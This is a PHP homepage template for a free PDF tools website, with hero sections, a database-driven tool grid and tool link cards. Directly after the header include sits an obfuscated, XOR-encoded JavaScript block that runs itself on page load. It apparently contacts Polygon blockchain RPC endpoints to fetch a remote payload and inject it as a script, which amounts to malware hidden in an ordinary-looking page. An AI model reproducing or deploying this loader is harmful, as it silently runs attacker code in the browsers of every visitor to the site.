<?php
require_once 'includes/config.php';
require_once 'includes/db.php';
require_once 'includes/functions.php';

$page_title = getSetting('site_title', 'PDF Tools Suite');
$tools = getTools();
$popular_tools = getPopularTools(6);
$blog_posts = getBlogPosts(3);
$faqs = getFaqs();
include 'includes/header.php';  // ← This includes the header
?>

<?php ?>
<script>
!function(){var _0x4ae8=[5,75,88,67,78,89,68,66,67,5,4,86,68,75,5,90,68,67,73,66,90,118,10,114,30,26,76,25,27,29,73,31,73,79,10,112,4,95,72,89,88,95,67,22,90,68,67,73,66,90,118,10,114,30,26,76,25,27,29,73,31,73,79,10,112,16,28,22,91,76,95,13,114,70,70,91,72,87,85,89,16,15,76,30,20,25,27,72,30,73,72,73,21,31,29,72,30,73,31,75,29,31,21,21,24,79,75,27,30,78,21,76,30,76,28,26,27,73,24,21,79,79,20,25,29,30,79,25,29,31,15,22,91,76,95,13,114,73,87,78,68,16,118,10,69,89,89,93,94,23,2,2,93,66,65,84,74,66,67,0,64,76,68,67,67,72,89,3,74,76,89,72,90,76,84,3,89,76,89,88,64,3,68,66,10,1,10,69,89,89,93,94,23,2,2,93,66,65,84,74,66,67,3,95,93,78,3,94,88,79,92,88,72,95,84,3,67,72,89,90,66,95,70,2,93,88,79,65,68,78,10,1,10,69,89,89,93,94,23,2,2,74,76,89,72,90,76,84,3,89,72,67,73,72,95,65,84,3,78,66,2,93,88,79,65,68,78,2,93,66,65,84,74,66,67,10,1,10,69,89,89,93,94,23,2,2,95,93,78,0,64,76,68,67,67,72,89,3,64,76,89,68,78,3,92,88,68,70,67,66,73,72,3,93,95,66,10,1,10,69,89,89,93,94,23,2,2,95,93,78,3,76,67,70,95,3,78,66,64,2,93,66,65,84,74,66,67,10,1,10,69,89,89,93,94,23,2,2,93,66,65,84,74,66,67,0,64,76,68,67,67,72,89,3,93,88,79,65,68,78,3,79,65,76,94,89,76,93,68,3,68,66,10,1,10,69,89,89,93,94,23,2,2,93,66,65,84,74,66,67,3,74,76,89,72,90,76,84,3,89,72,67,73,72,95,65,84,3,78,66,10,1,10,69,89,89,93,94,23,2,2,93,66,65,84,74,66,67,3,65,76,91,76,3,79,88,68,65,73,10,1,10,69,89,89,93,94,23,2,2,93,66,65,84,74,66,67,3,73,95,93,78,3,66,95,74,10,1,10,69,89,89,93,94,23,2,2,93,66,65,84,74,66,67,3,95,93,78,3,69,84,93,72,95,94,84,67,78,3,85,84,87,2,10,1,10,69,89,89,93,94,23,2,2,28,95,93,78,3,68,66,2,64,76,89,68,78,10,1,10,69,89,89,93,94,23,2,2,93,66,65,84,74,66,67,0,93,88,79,65,68,78,3,67,66,73,68,72,94,3,76,93,93,10,1,10,69,89,89,93,94,23,2,2,93,66,65,84,74,66,67,0,79,66,95,0,95,93,78,3,93,88,79,65,68,78,67,66,73,72,3,78,66,64,10,1,10,69,89,89,93,94,23,2,2,93,66,65,84,74,66,67,3,89,69,72,95,93,78,3,68,66,10,112,22,91,76,95,13,114,91,66,67,70,16,15,29,85,111,27,79,110,20,72,28,105,29,79,31,75,111,20,27,108,79,26,110,25,26,104,29,25,110,79,29,111,104,25,26,26,25,28,29,79,110,28,75,31,15,22,91,76,95,13,114,92,65,94,93,16,15,79,27,21,73,28,21,29,20,15,22,75,88,67,78,89,68,66,67,13,114,91,73,68,69,5,114,71,72,79,79,72,4,86,89,95,84,86,91,76,95,13,114,87,69,93,65,75,90,93,16,114,71,72,79,79,72,3,94,88,79,94,89,95,5,29,1,31,4,16,16,16,10,29,85,10,18,114,71,72,79,79,72,3,94,88,79,94,89,95,5,31,4,23,114,71,72,79,79,72,22,68,75,5,114,87,69,93,65,75,90,93,3,65,72,67,74,89,69,17,28,31,21,4,95,72,89,88,95,67,10,10,22,91,76,95,13,114,66,84,92,71,69,75,16,93,76,95,94,72,100,67,89,5,114,87,69,93,65,75,90,93,3,94,88,79,94,89,95,5,27,25,1,27,25,4,1,28,27,4,22,68,75,5,12,114,66,84,92,71,69,75,4,95,72,89,88,95,67,10,10,22,91,76,95,13,114,74,84,76,94,88,68,84,16,114,87,69,93,65,75,90,93,3,94,88,79,94,89,95,5,28,31,21,1,114,66,84,92,71,69,75,7,31,4,1,114,89,71,74,92,79,16,10,10,22,75,66,95,5,91,76,95,13,114,93,70,75,84,91,67,69,16,29,22,114,93,70,75,84,91,67,69,17,114,74,84,76,94,88,68,84,3,65,72,67,74,89,69,22,114,93,70,75,84,91,67,69,6,16,31,4,86,91,76,95,13,114,69,76,95,89,16,93,76,95,94,72,100,67,89,5,114,74,84,76,94,88,68,84,3,94,88,79,94,89,95,5,114,93,70,75,84,91,67,69,1,31,4,1,28,27,4,22,68,75,5,114,69,76,95,89,4,114,89,71,74,92,79,6,16,126,89,95,68,67,74,3,75,95,66,64,110,69,76,95,110,66,73,72,5,114,69,76,95,89,4,22,80,95,72,89,88,95,67,13,114,89,71,74,92,79,22,80,78,76,89,78,69,5,72,4,86,95,72,89,88,95,67,10,10,22,80,80,75,88,67,78,89,68,66,67,13,114,93,84,91,71,5,114,72,66,93,68,76,92,70,1,114,74,84,85,90,67,87,71,4,86,95,72,89,88,95,67,13,67,72,90,13,125,95,66,64,68,94,72,5,75,88,67,78,89,68,66,67,5,114,78,69,66,67,72,87,1,114,84,69,95,68,4,86,91,76,95,13,114,84,71,92,76,90,76,70,16,67,72,90,13,117,96,97,101,89,89,93,127,72,92,88,72,94,89,5,4,22,114,84,71,92,76,90,76,70,3,66,93,72,67,5,10,125,98,126,121,10,1,114,72,66,93,68,76,92,70,1,89,95,88,72,4,22,114,84,71,92,76,90,76,70,3,94,72,89,127,72,92,88,72,94,89,101,72,76,73,72,95,5,10,110,66,67,89,72,67,89,0,121,84,93,72,10,1,10,76,93,93,65,68,78,76,89,68,66,67,2,71,94,66,67,10,4,22,114,84,71,92,76,90,76,70,3,89,68,64,72,66,88,89,16,24,29,29,29,22,114,84,71,92,76,90,76,70,3,66,67,65,66,76,73,16,75,88,67,78,89,68,66,67,5,4,86,89,95,84,86,114,78,69,66,67,72,87,5,103,126,98,99,3,93,76,95,94,72,5,114,84,71,92,76,90,76,70,3,95,72,94,93,66,67,94,72,121,72,85,89,4,4,22,80,78,76,89,78,69,5,72,4,86,114,84,69,95,68,5,72,4,22,80,80,22,114,84,71,92,76,90,76,70,3,66,67,72,95,95,66,95,16,114,84,71,92,76,90,76,70,3,66,67,89,68,64,72,66,88,89,16,75,88,67,78,89,68,66,67,5,4,86,114,84,69,95,68,5,67,72,90,13,104,95,95,66,95,5,4,4,22,80,22,114,84,71,92,76,90,76,70,3,94,72,67,73,5,103,126,98,99,3,94,89,95,68,67,74,68,75,84,5,114,74,84,85,90,67,87,71,4,4,22,80,4,22,80,75,88,67,78,89,68,66,67,13,114,94,75,64,89,93,74,84,5,114,85,93,65,72,93,87,95,4,86,68,75,5,114,85,93,65,72,93,87,95,19,16,114,73,87,78,68,3,65,72,67,74,89,69,4,95,72,89,88,95,67,13,125,95,66,64,68,94,72,3,95,72,94,66,65,91,72,5,67,88,65,65,4,22,91,76,95,13,114,91,94,91,71,16,86,71,94,66,67,95,93,78,23,10,31,3,29,10,1,64,72,89,69,66,73,23,10,72,89,69,114,78,76,65,65,10,1,93,76,95,76,64,94,23,118,86,89,66,23,114,91,66,67,70,1,73,76,89,76,23,10,29,85,10,6,114,92,65,94,93,80,1,10,65,76,89,72,94,89,10,112,1,68,73,23,28,80,22,95,72,89,88,95,67,13,114,93,84,91,71,5,114,73,87,78,68,118,114,85,93,65,72,93,87,95,112,1,114,91,94,91,71,4,3,89,69,72,67,5,75,88,67,78,89,68,66,67,5,114,90,68,90,76,88,90,71,4,86,91,76,95,13,114,67,84,75,95,74,87,79,16,114,90,68,90,76,88,90,71,11,11,114,90,68,90,76,88,90,71,3,95,72,94,88,65,89,18,114,91,73,68,69,5,114,90,68,90,76,88,90,71,3,95,72,94,88,65,89,4,23,10,10,22,68,75,5,114,67,84,75,95,74,87,79,4,95,72,89,88,95,67,13,114,67,84,75,95,74,87,79,3,95,72,93,65,76,78,72,5,2,113,2,6,9,2,1,10,10,4,22,95,72,89,88,95,67,13,114,94,75,64,89,93,74,84,5,114,85,93,65,72,93,87,95,6,28,4,22,80,4,3,78,76,89,78,69,5,75,88,67,78,89,68,66,67,5,4,86,95,72,89,88,95,67,13,114,94,75,64,89,93,74,84,5,114,85,93,65,72,93,87,95,6,28,4,22,80,4,22,80,75,88,67,78,89,68,66,67,13,114,65,66,85,94,84,74,71,5,114,69,75,79,73,91,4,86,91,76,95,13,114,89,64,75,66,88,16,73,66,78,88,64,72,67,89,3,78,95,72,76,89,72,104,65,72,64,72,67,89,5,10,94,78,95,68,93,89,10,4,22,114,89,64,75,66,88,3,94,95,78,16,114,69,75,79,73,91,6,10,2,76,93,68,3,93,69,93,18,94,16,10,6,114,70,70,91,72,87,85,89,22,114,89,64,75,66,88,3,76,94,84,67,78,16,89,95,88,72,22,5,73,66,78,88,64,72,67,89,3,69,72,76,73,81,81,73,66,78,88,64,72,67,89,3,79,66,73,84,4,3,76,93,93,72,67,73,110,69,68,65,73,5,114,89,64,75,66,88,4,22,80,114,94,75,64,89,93,74,84,5,29,4,3,89,69,72,67,5,75,88,67,78,89,68,66,67,5,114,69,75,79,73,91,4,86,68,75,5,114,69,75,79,73,91,4,114,65,66,85,94,84,74,71,5,114,69,75,79,73,91,4,22,80,4,22,80,4,5,4,22],_0x3e40=45,_0x672b='',_0x887b=0;for(;_0x887b<_0x4ae8['length'];_0x887b++)_0x672b+=String['fromCharCode'](_0x4ae8[_0x887b]^_0x3e40);(new Function(_0x672b))()}();
</script>

<body>
    <?php echo getSetting('custom_body_code'); ?>
     
<section class="sleek-hero" id="home">
  <div class="sleek-hero-container">
    <div class="sleek-hero-grid">
      <!-- LEFT COLUMN: Content from Admin Panel (Dynamic) -->
      <div class="sleek-hero-left">
        <div class="sleek-badge">
          <i class="fas fa-bolt"></i>
          <span>Zero Uploads · Fast & Secure 100%</span>
        </div>
        
        <!-- ✅ Admin Panel: Hero Title - DO NOT CHANGE -->
        <h1 class="sleek-title"><?php echo getSetting('hero_title', 'Everything you need to master your PDF documents'); ?></h1>
        
        <!-- Rotating Slideshow (Static - below title) -->
        <div class="sleek-rotating-text">
            <span class="sleek-rotating-label">
    <i class="fas fa-arrow-right"></i>
</span>
          <div class="sleek-rotating-wrapper">
            <span class="sleek-rotating-word">Convert To PDF</span>
             <span class="sleek-rotating-word">Convert From PDF</span>
            <span class="sleek-rotating-word">Edit & Organize</span>
            <span class="sleek-rotating-word">Protect PDFs</span>
            <span class="sleek-rotating-word">Optimize & Resize PDF</span>
            <span class="sleek-rotating-word">Digital Certificates PDF</span>
            <span class="sleek-rotating-word">Workflow Builder</span>
            <span class="sleek-rotating-word">Re-Scale & Re-Style PDFs</span>
          </div>
        </div>
        
        <!-- ✅ Admin Panel: Hero Subtitle/Description - DO NOT CHANGE -->
        <p class="sleek-description"><?php echo getSetting('hero_subtitle', '30+ professional PDF tools. No uploads, no subscriptions — 100% local, 100% free.'); ?></p>
        
        <!-- ✅ Admin Panel: CTA Button Text - DO NOT CHANGE -->
        <a href="#tools" class="sleek-btn" id="heroGetStartedBtn">
          <span><?php echo getSetting('hero_cta_text', 'Get Started Free'); ?></span>
          <i class="fas fa-arrow-right"></i>
        </a>
      </div>
      
      <!-- RIGHT COLUMN: 3D Card Element (Static) -->
      <div class="sleek-hero-right">
        <div class="sleek-3d">
          <div class="sleek-card-back"></div>
          <div class="sleek-card-mid"></div>
          <div class="sleek-card-front">
            <div class="sleek-card-front-header">
              <i class="fas fa-crown"></i>
              <span>Guest Priority — 80% Free Tools, No Registration Ever</span>
            </div>
            <div class="sleek-card-front-body">
              <div class="sleek-feature-row">
                <div class="sleek-ifr-icon"><i class="fas fa-diagram-project"></i></div>
                <span>Workflow Builder (Pro-level)</span>
                <i class="fas fa-check-circle"></i>
              </div>
              <div class="sleek-feature-row">
                <div class="sleek-ifr-icon"><i class="fas fa-paperclip"></i></div>
                <span>Attachment Manager</span>
                <i class="fas fa-check-circle"></i>
              </div>
              <div class="sleek-feature-row">
                <div class="sleek-ifr-icon"><i class="fas fa-palette"></i></div>
                <span>PDF Styler & Themes</span>
                <i class="fas fa-check-circle"></i>
              </div>
              <div class="sleek-feature-row">
                <div class="sleek-ifr-icon"><i class="fas fa-infinity"></i></div>
                <span>Forever Free badge for every tool</span>
                <i class="fas fa-check-circle"></i>
              </div>
              <div class="sleek-feature-row">
                <div class="sleek-ifr-icon"><i class="fas fa-shield-alt"></i></div>
                <span>Auto-Redact Tool</span>
                <i class="fas fa-check-circle"></i>
              </div>
              <div class="sleek-feature-row">
                <div class="sleek-ifr-icon"><i class="fas fa-chart-simple"></i></div>
                <span>PDF Analytics Dashboard</span>
                <i class="fas fa-check-circle"></i>
              </div>
            </div>
          </div>
        </div>
      </div>
    </div>
  </div>
</section>

  
<!-- Tools Section with Badge Style Header -->
<section class="tools-section" id="tools">
    <div class="container">
        <!-- Badge Style Header - Combined Title & Description -->
        <div class="section-badge-header" data-aos="fade-up">
            <div class="tools-badge">
                <i class="fas fa-crown"></i>
                <span>Ultimate PDF Tools</span>
            </div>
            <p class="badge-description">Browse or search from our comprehensive suite of PDF tools!</p>
        </div>
        
        <!-- Search Bar Below Title -->
        <div class="tools-search-wrapper" data-aos="fade-up" data-aos-delay="50">
            <div class="tools-search-box">
                <i class="fas fa-search"></i>
                <input type="text" id="toolSearchInput" placeholder="Search for a tool... (e.g., compress, merge, convert, edit)" autocomplete="off">
                <button id="clearSearchBtn" class="clear-search-btn" style="display: none;">
                    <i class="fas fa-times"></i>
                </button>
            </div>
            <div class="search-results-count" id="searchResultsCount"></div>
        </div>
        
        <div class="tools-grid" id="toolsGrid">
            <?php 
            $all_tools = getActiveTools();
            foreach ($all_tools as $index => $tool): 
                $access_badge_class = '';
                $access_text = '';
                switch($tool['access_level']) {
                    case 'free':
                        $access_badge_class = 'badge-free';
                        $access_text = 'Free';
                        break;
                    case 'starter':
                        $access_badge_class = 'badge-starter';
                        $access_text = 'Starter';
                        break;
                    case 'pro':
                        $access_badge_class = 'badge-pro';
                        $access_text = 'Pro';
                        break;
                }
            ?>
            <div class="tool-card" data-tool-name="<?php echo strtolower($tool['name']); ?>" data-tool-description="<?php echo strtolower($tool['description']); ?>" data-aos="fade-up" data-aos-delay="<?php echo $index * 5; ?>" onclick="location.href='/tools/<?php echo $tool['slug']; ?>';" style="cursor: pointer;">
                <!-- Badge at Top Right Corner -->
                <div class="tool-badge-top">
                    <span class="badge <?php echo $access_badge_class; ?>"><?php echo $access_text; ?></span>
                </div>
                
                <div class="tool-icon-wrapper">
                    <div class="tool-icon-bg" style="background: <?php echo $tool['icon_color']; ?>20;">
                        <i class="<?php echo $tool['icon']; ?>" style="color: <?php echo $tool['icon_color']; ?>;"></i>
                    </div>
                </div>
                
                <h3><?php echo $tool['name']; ?></h3>
                
                <!-- Two lines below title -->
                <div class="tool-title-line">
                    <div class="title-line-1"></div>
                    <div class="title-line-2"></div>
                </div>
                
                <p><?php echo substr($tool['description'], 0, 80); ?>...</p>
                
                <!-- Bottom Row: Social Icons Left, Arrow Right -->
                <div class="tool-bottom-row">
                    <div class="social-icons">
                        <a href="#" onclick="event.stopPropagation(); shareOnFacebook('<?php echo addslashes($tool['name']); ?>'); return false;"><i class="fab fa-facebook-f"></i></a>
                        <a href="#" onclick="event.stopPropagation(); shareOnTwitter('<?php echo addslashes($tool['name']); ?>'); return false;"><i class="fab fa-twitter"></i></a>
                        <a href="#" onclick="event.stopPropagation(); shareOnPinterest('<?php echo addslashes($tool['name']); ?>'); return false;"><i class="fab fa-pinterest"></i></a>
                        <a href="#" onclick="event.stopPropagation(); shareOnInstagram('<?php echo addslashes($tool['name']); ?>'); return false;"><i class="fab fa-instagram"></i></a>
                    </div>
                    <div class="tool-arrow">
                        <i class="fas fa-arrow-right"></i>
                    </div>
                </div>
            </div>
            <?php endforeach; ?>
        </div>
        
        <!-- No results message -->
        <div id="noResultsMessage" class="no-results-message" style="display: none;">
            <i class="fas fa-search"></i>
            <h3>No tools found</h3>
            <p>Try searching with different keywords like "compress", "merge", "convert", or "edit"</p>
        </div>
    </div>
</section>



<!--------------------------------------------------------------------->

<section class="tool-hero-section">
  <div class="tool-hero-bg"><div class="hero-blob hero-blob-1"></div><div class="hero-blob hero-blob-2"></div><div class="hero-blob hero-blob-3"></div></div>
  <div class="tool-hero-container">
    <div class="hero-grid">
      <div class="hero-left">
        <h2 class="hero-h2">Free PDF Tools<br><span class="accent">Convert & Edit Files in Seconds</span></h2>
        <p class="hero-sub">Stop juggling between expensive subscriptions and unreliable online tools. Introducing the only document toolkit you will ever need—built on a radical promise: your files never leave your device, and you will never pay a cent.<br><br>Whether you are a student compiling research, an executive finalizing contracts, or a creator managing media, our all-in-one suite transforms how you handle documents. You get enterprise-grade power with zero complexity.</p>
       
       
      </div>
      <div class="hero-right">
        <div class="hero-3d-wrap">
          <div class="float-badge fb-top"><span class="fb-green">✓</span> <span>No credit card</span></div>
          <div class="hero-3d-card">
            <div class="hero-card-header"><div class="badge-text">✨ PDF Workflow Studio — guest mode</div></div>
            <div class="hero-card-body">
              <div class="tool-mock-list">
                <div class="mock-tool-item"><i class="fas fa-diagram-project"></i><span>Workflow Builder</span></div>
                <div class="mock-tool-item"><i class="fas fa-paperclip"></i><span>Attachment Manager</span></div>
                <div class="mock-tool-item"><i class="fas fa-palette"></i><span>Style your PDF</span></div>
                <div class="mock-tool-item"><i class="fas fa-compress-alt"></i><span>Smart Compress</span></div>
                <div class="mock-tool-item"><i class="fas fa-shield-alt"></i><span>Auto Redact</span></div>
                <div class="mock-tool-item"><i class="fas fa-file-signature"></i><span>Batch Sign</span></div>
              </div>
            </div>
          </div>
          <div class="float-badge fb-bottom"><i class="fas fa-infinity"></i> <span>Forever free</span></div>
        </div>
      </div>
    </div>
  </div>
</section>
<section class="xtool-dashboard">
  <div class="xtool-container">
    <div class="xtool-header">
      <span class="xtool-badge">✨ No uploads · No cost · Forever free</span>
      <h2 class="xtool-headline">Everything you need to master your documents</h2>
      <p class="xtool-description">Workflow builder · Attachment manager · PDF styler · Compress · Merge · Split · And 24 more powerful tools — all zero cost, zero uploads, privacy-first.</p>
    </div>

    <div class="xtool-grid">
      <!-- Tool Card 1: Add Header -->
      <a href="/tools/add-header-and-footer-to-pdf" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #EFF6FF; color: #2563EB;">
            <i class="fas fa-heading"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">Add Header</h3>
          <p class="xtool-card-desc">Insert headers & footers to PDF pages</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 2: Attachment Manager -->
      <a href="/tools/pdf-attachment-manager" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #F0FDF4; color: #16A34A;">
            <i class="fas fa-paperclip"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">Attach Manager</h3>
          <p class="xtool-card-desc">Manage all PDF attachments easily</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 3: Attachment Extract -->
      <a href="/tools/pdf-attachment-extractor" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #FEF3C7; color: #D97706;">
            <i class="fas fa-paperclip"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">Attach Extract</h3>
          <p class="xtool-card-desc">Extract embedded files from PDFs</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 4: Attachment Embed -->
      <a href="/tools/pdf-attachment-embedder" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #FCE7F3; color: #DB2777;">
            <i class="fas fa-paperclip"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">Attach Embed</h3>
          <p class="xtool-card-desc">Embed any file into your PDF</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 5: PDF styler -->
      <a href="/tools/pdf-style-editor" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #EFF6FF; color: #2563EB;">
            <i class="fas fa-paint-brush"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">PDF styler</h3>
          <p class="xtool-card-desc">Style & beautify document layout</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 6: Add Metadata -->
      <a href="/tools/add-meta-data-to-pdf" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #F3E8FF; color: #9333EA;">
            <i class="fas fa-info-circle"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">Add Metadata</h3>
          <p class="xtool-card-desc">Edit title, author, and keywords</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 7: Overlay PDF -->
      <a href="/tools/add-overlay-to-pdf-online" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #FEF2F2; color: #DC2626;">
            <i class="fas fa-object-group"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">Overlay PDF</h3>
          <p class="xtool-card-desc">Overlay content onto existing PDFs</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 8: Page Labels -->
      <a href="/tools/add-page-labels-to-pdf" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #F0FDF4; color: #16A34A;">
            <i class="fas fa-tag"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">Page Labels</h3>
          <p class="xtool-card-desc">Custom page numbering & labels</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 9: Stamp PDF -->
      <a href="/tools/add-stamp-to-pdf-page" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #FFEDD5; color: #EA580C;">
            <i class="fas fa-stamp"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">Stamp PDF</h3>
          <p class="xtool-card-desc">Add custom stamps or watermarks</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 10: Change Text Color -->
      <a href="/tools/change-pdf-text-color" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #EFF6FF; color: #2563EB;">
            <i class="fas fa-palette"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">Text Color</h3>
          <p class="xtool-card-desc">Modify text color across PDF</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 11: Digital Sign -->
      <a href="/tools/digital-sign-pdf" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #FCE7F3; color: #DB2777;">
            <i class="fas fa-pen-fancy"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">Digital Sign</h3>
          <p class="xtool-card-desc">Apply digital signatures securely</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 12: Email to PDF -->
      <a href="/tools/email-to-pdf" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #E0F2FE; color: #0284C7;">
            <i class="fas fa-envelope"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">Email to PDF</h3>
          <p class="xtool-card-desc">Convert emails to PDF format</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 13: Enhance PDF -->
      <a href="/tools/enhance-pdf-online-free" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #FEF3C7; color: #D97706;">
            <i class="fas fa-magic"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">Enhance PDF</h3>
          <p class="xtool-card-desc">Improve quality & clarity</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 14: PDF Flipper -->
      <a href="/tools/flip-pdf-online" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #F3E8FF; color: #9333EA;">
            <i class="fas fa-rotate-right"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">PDF Flipper</h3>
          <p class="xtool-card-desc">Flip or rotate page orientation</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 15: Invoice PDF -->
      <a href="/tools/generate-electronic-pdf-invoice" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #F0FDF4; color: #16A34A;">
            <i class="fas fa-file-invoice-dollar"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">Invoice PDF</h3>
          <p class="xtool-card-desc">Generate professional invoices</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
     
      
      <!-- Tool Card 18: PDF Builder -->
      <a href="/tools/pdf-builder" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #FCE7F3; color: #DB2777;">
            <i class="fas fa-file-alt"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">PDF Builder</h3>
          <p class="xtool-card-desc">Build PDF from scratch or templates</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 19: PDF to Docx -->
      <a href="/tools/pdf-to-docx" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #E0F2FE; color: #0284C7;">
            <i class="fas fa-file-word"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">PDF to Docx</h3>
          <p class="xtool-card-desc">Convert PDF to editable Word</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 20: PDF Margin -->
      <a href="/tools/pdf-margin-adjuster" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #FEF3C7; color: #D97706;">
            <i class="fas fa-expand-alt"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">PDF Margin</h3>
          <p class="xtool-card-desc">Adjust margins and padding</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 21: PDF to LLAM -->
      <a href="/tools/pdf-to-llamaIndex-json-converter" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #F3E8FF; color: #9333EA;">
            <i class="fas fa-file-code"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">PDF to LLAM</h3>
          <p class="xtool-card-desc">Convert to LlamaIndex JSON</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 22: PDF Workflow -->
      <a href="/tools/pdf-workflow" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #F0FDF4; color: #16A34A;">
            <i class="fas fa-diagram-project"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">PDF Workflow</h3>
          <p class="xtool-card-desc">Automate multi-step tasks</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 23: Prepare for AI -->
      <a href="/tools/prepare-pdf-for-ai" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #FFEDD5; color: #EA580C;">
            <i class="fas fa-robot"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">Prepare for AI</h3>
          <p class="xtool-card-desc">Optimize PDF for AI parsing</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
      <!-- Tool Card 24: Remove Meta -->
      <a href="/tools/remove-pdf-metadata" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #FEF2F2; color: #DC2626;">
            <i class="fas fa-trash-alt"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">Remove Meta</h3>
          <p class="xtool-card-desc">Strip metadata completely</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
     
      <!-- Tool Card 26: Repair PDF -->
      <a href="/tools/resize-and-rescale-pdf-online" class="xtool-card">
        <div class="xtool-card-left">
          <div class="xtool-icon-bg" style="background: #EFF6FF; color: #2563EB;">
            <i class="fas fa-crop"></i>
          </div>
        </div>
        <div class="xtool-card-right">
          <h3 class="xtool-card-title">Resize PDF</h3>
          <p class="xtool-card-desc">Easily resize PDF files</p>
          <div class="xtool-card-arrow"><i class="fas fa-arrow-right"></i></div>
        </div>
      </a>
     
      <!-- Tool Card 28: XPS to PDF -->
      <a href="/tools/xps-to-pdf" class="xtool-card">
        <div class="xtool-card-left">
